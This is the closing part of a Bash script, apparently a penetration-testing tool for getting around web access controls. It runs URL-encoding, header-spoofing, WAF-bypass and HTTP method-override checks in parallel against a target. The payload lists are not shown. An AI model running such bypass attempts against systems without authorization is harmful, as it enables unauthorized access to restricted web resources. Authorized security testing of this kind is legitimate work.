    echo -e "${yellow}[i] Base method: ${override_base_method}  ->  Target method: ${override_target_method}${end}"
    [[ -n "$proxy" ]] && echo -e "${yellow}[i] Proxy: ${proxy}${end}"

    if [[ ${#filter_sizes[@]} -gt 0 ]]; then
        echo -e "${yellow}[i] Filtering sizes: ${filter_sizes[*]}${end}"
    fi
    if [[ -n "$filter_regex" ]]; then
        echo -e "${yellow}[i] Filtering regex: ${filter_regex}${end}"
    fi
    echo -e "${yellow}[i] Request timeout: ${timeout}s${end}"
    [[ "$follow_redirects" == "true" ]] && echo -e "${yellow}[i] Following redirects: enabled${end}"

    for h in "${override_header_names[@]}"; do
        run_override_check "header" "$h" &
        if [[ $(jobs -r | wc -l) -ge $max_jobs ]]; then
            wait -n
        fi
    done

    run_override_check "param" "_method" &
    if [[ $(jobs -r | wc -l) -ge $max_jobs ]]; then
        wait -n
    fi

    run_override_check "query" "_method" &
    if [[ $(jobs -r | wc -l) -ge $max_jobs ]]; then
        wait -n
    fi

    wait
}

encode_bypass() {
    echo -e "${blue}+--------------------------------+${end}"
    echo -e "${cyan}|[+] URL Encode Bypass (Parallel)|${end}"
    echo -e "${blue}+--------------------------------+${end}"
    [[ -n "$proxy" ]] && echo -e "${yellow}[i] Proxy: ${proxy}${end}"

    if [[ ${#filter_sizes[@]} -gt 0 ]]; then
        echo -e "${yellow}[i] Filtering sizes: ${filter_sizes[*]}${end}"
    fi
    if [[ -n "$filter_regex" ]]; then
        echo -e "${yellow}[i] Filtering regex: ${filter_regex}${end}"
    fi
    echo -e "${yellow}[i] Request timeout: ${timeout}s${end}"
    [[ "$follow_redirects" == "true" ]] && echo -e "${yellow}[i] Following redirects: enabled${end}"

    set -f
    while IFS= read -r p || [[ -n "$p" ]]; do
        [[ -z "$p" ]] && continue

        run_check "$p" &

        if [[ $(jobs -r | wc -l) -ge $max_jobs ]]; then
            wait -n
        fi
    done < "payloads.txt"

    wait
    set +f
}

header_bypass() {
    echo -e "${blue}+----------------------------+${end}"
    echo -e "${cyan}|[+] Header Bypass (Parallel)|${end}"
    echo -e "${blue}+----------------------------+${end}"
    [[ -n "$proxy" ]] && echo -e "${yellow}[i] Proxy: ${proxy}${end}"

    if [[ ${#filter_sizes[@]} -gt 0 ]]; then
        echo -e "${yellow}[i] Filtering sizes: ${filter_sizes[*]}${end}"
    fi
    if [[ -n "$filter_regex" ]]; then
        echo -e "${yellow}[i] Filtering regex: ${filter_regex}${end}"
    fi
    echo -e "${yellow}[i] Request timeout: ${timeout}s${end}"
    [[ "$follow_redirects" == "true" ]] && echo -e "${yellow}[i] Following redirects: enabled${end}"

    for header in "${header_bypasses[@]}"; do
        [[ -z "$header" ]] && continue

        run_header_check "$header" &

        if [[ $(jobs -r | wc -l) -ge $max_jobs ]]; then
            wait -n
        fi
    done

    wait
}

waf_bypass() {
    echo -e "${blue}+---------------------------+${end}"
    echo -e "${cyan}|[+] WAF Bypass (Parallel)  |${end}"
    echo -e "${blue}+---------------------------+${end}"
    [[ -n "$proxy" ]] && echo -e "${yellow}[i] Proxy: ${proxy}${end}"

    if [[ ${#filter_sizes[@]} -gt 0 ]]; then
        echo -e "${yellow}[i] Filtering sizes: ${filter_sizes[*]}${end}"
    fi
    if [[ -n "$filter_regex" ]]; then
        echo -e "${yellow}[i] Filtering regex: ${filter_regex}${end}"
    fi
    echo -e "${yellow}[i] Request timeout: ${timeout}s${end}"
    [[ "$follow_redirects" == "true" ]] && echo -e "${yellow}[i] Following redirects: enabled${end}"

    for header in "${waf_bypass_headers[@]}"; do
        [[ -z "$header" ]] && continue

        run_header_check "$header" &

        if [[ $(jobs -r | wc -l) -ge $max_jobs ]]; then
            wait -n
        fi
    done

    wait
}

main() {
    banner

    if [[ "$test_mode" == "url" ]]; then
        encode_bypass
        if [[ "$waf_bypass" == "true" ]]; then
            echo ""
            waf_bypass
        fi
    elif [[ "$test_mode" == "all" ]]; then
        encode_bypass
        echo ""
        header_bypass
        if [[ "$waf_bypass" == "true" ]]; then
            echo ""
            waf_bypass
        fi
    fi

    if [[ "$method_bypass_mode" == "true" ]]; then
        echo ""
        method_bypass
    fi

    if [[ "$method_override_mode" == "true" ]]; then
        echo ""
        method_override_bypass
    fi
}

main
